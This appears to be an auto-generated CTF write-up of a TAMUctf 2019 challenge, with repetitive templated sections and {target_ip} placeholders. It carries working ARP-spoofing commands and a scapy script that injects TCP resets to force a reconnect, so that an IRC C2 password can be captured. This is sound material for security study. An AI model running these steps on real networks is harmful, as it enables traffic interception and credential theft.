# C2 Traffic and Protocol Analysis - ARP Spoof + TCP RST Injection to Capture IRC C2 Creds (TAMUctf 2019)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-50980D9B55B30372`
> Repository: ljagiello/ctf-skills
> Original path: ctf-malware/c2-and-protocols.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-malware/c2-and-protocols.md#arp-spoof-tcp-rst-injection-to-capture-irc-c2-creds-tamuctf-2019
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(Alt-F4 for Ops): CTF network looks empty (nmap on {target_ip}/28 shows only a gateway at .1 and one peer at .2), but the gateway routes to a hidden IRC C2 server ({target_ip}). Legitimate clients connect with a PASS command we never get to see. Mount a classic MITM:

## Concept

Apply the documented ARP Spoof + TCP RST Injection to Capture IRC C2 Creds (TAMUctf 2019) technique when a challenge shows the same pattern.

## Objective

Apply the documented ARP Spoof + TCP RST Injection to Capture IRC C2 Creds (TAMUctf 2019) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- (Alt-F4 for Ops): CTF network looks empty (nmap on {target_ip}/28 shows only a gateway at .1 and one peer at .2), but the gateway routes to a hidden IRC C2 server ({target_ip}). Le
- ARP Spoof + TCP RST Injection to Capture IRC C2 Creds (TAMUctf 2019)

## Tools

nmap, python, wireshark, tcpdump

## Phases

### analysis: Recognize ARP Spoof + TCP RST Injection to Capture IRC C2 Creds (TAMUctf 2019)

(Alt-F4 for Ops): CTF network looks empty (nmap on {target_ip}/28 shows only a gateway at .1 and one peer at .2), but the gateway routes to a hidden IRC C2 server ({target_ip}). Legitimate clients connect with a PASS command we never get to see. Mount a classic MITM:

### exploitation: ARP Spoof + TCP RST Injection to Capture IRC C2 Creds (TAMUctf 2019)

Apply the documented arp spoof + tcp rst injection to capture irc c2 creds (tamuctf 2019) technique with challenge-specific parameters and inspect the result.

```bash
# 1. Poison the LAN so .2's traffic to .1 flows through our box
sudo arpspoof -i tap0 -r -t {target_ip} {target_ip}

# 2. Route the hidden subnet through the spoofed gateway
sudo route add -net {target_ip}/28 gw {target_ip} dev tap0

# 3. Wireshark / tcpdump reveals the IRC server, but we land mid-session
#    (no PASS captured). Force a reconnect by spoofing a TCP RST.
```

### analysis: ARP Spoof + TCP RST Injection to Capture IRC C2 Creds (TAMUctf 2019) (implementation 2)

Apply the documented arp spoof + tcp rst injection to capture irc c2 creds (tamuctf 2019) technique with challenge-specific parameters and inspect the result.

```python
from scapy.all import sniff, send, IP, TCP
VICTIM, SERVER = "{target_ip}", "{target_ip}"

def kill(p):
    if p.haslayer(TCP) and p[IP].src == VICTIM and p[TCP].dport == 6667:
        rst = IP(src=SERVER, dst=VICTIM) / TCP(
            sport=6667, dport=p[TCP].sport,
            seq=p[TCP].ack, flags="R")
        send(rst, verbose=0)

sniff(iface="tap0", filter=f"host {SERVER} and tcp port 6667", prn=kill)
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-malware/c2-and-protocols.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-malware/c2-and-protocols.md#arp-spoof-tcp-rst-injection-to-capture-irc-c2-creds-tamuctf-2019

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
